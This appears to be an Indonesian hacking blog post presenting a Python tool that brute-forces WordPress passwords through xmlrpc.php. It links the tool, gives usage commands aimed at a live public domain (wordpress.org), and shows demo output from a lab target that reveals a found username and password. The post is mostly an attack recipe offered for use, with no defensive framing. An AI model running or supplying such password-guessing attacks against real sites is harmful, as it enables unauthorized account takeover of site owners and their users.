---
title: Hack WordPress with XMLRPC Bruteforcer
date: '2019-11-08T11:58:00+07:00'
lastmod: '2019-11-08T11:58:00+07:00'
url: /hack-wordpress-with-xmlrpc-bruteforcer/
author: Danang Avan M
categories:
- Hacking
- Hacking Tools
tags: []
description: XMLRPC Brutforce Tools yang menargetkan WordPress yang ditulis dengan Python 3. Dalam konteks xmlrpc brute forcing, tools ini…
wp_id: 2675
authors:
- dalpan
---

XMLRPC Brutforce Tools yang menargetkan WordPress yang ditulis dengan Python 3. Dalam konteks xmlrpc brute forcing, tools ini lebih cepat daripada Hydra dan WpScan. Bahkan up to 1000 kata sandi per detik.

[![](xmlrpc-bruteforcer-tegal1337-681264.png)](xmlrpc-bruteforcer-tegal1337-681264.png)

Ok kali ini saya akan membahas mengenai web security kembali yang berfokus ke salah satu CMS paling populer saat ini yaitu WordPress.

Salah satu metode penyerangan yang sangat populer pada CMS yang sangat populer ini salah staunya adalah Bruteforce Attack.  
Bruteforce sendiri adalah metode untuk meretas password (password cracking) dengan cara mencoba semua kemungkinan kombinasi yang ada pada “wordlist“. Metode ini tidak dijamin akan berhasil menemukan password yang ingin diretas.

Yuk langsung ke tutorial :

Download scriptnya disini : <https://github.com/kavishgr/xmlrpc-bruteforcer>

Cara menggunakanya :

```
python3 xmlrcpbruteforce.py http://wordpress.org/xmlrpc.php passwords.txt username
python3 xmlrpcbruteforce.py http://wordpress.org/xmlrpc.php passwords.txt userlist.txt
```

Kalau muncul pesan seperti ini “xml.etree.ElementTree.ParseError:” hapus www atau https.

Demo :

```
tegal1337 $ kavish$ python3 xmlrpcbruteforce.py http://192.168.100.34/xmlrpc.php 10k-most-common.txt elliot

---------------Examining Target--------------------

[>] Target is vulnerable.

--=[Target: http://192.168.100.34/xmlrpc.php]=--

         [...Bruteforcing...]--=[Tried: 1000 passwords]=--
--=[Tried: 2000 passwords]=--
--=[Tried: 3000 passwords]=--
--------------- BRUTEFORCE SUCCESSFULL  ---------------
--=[User found]=--
Login: elliot
Password: ER28-0652
--=[Exiting...]=--
```
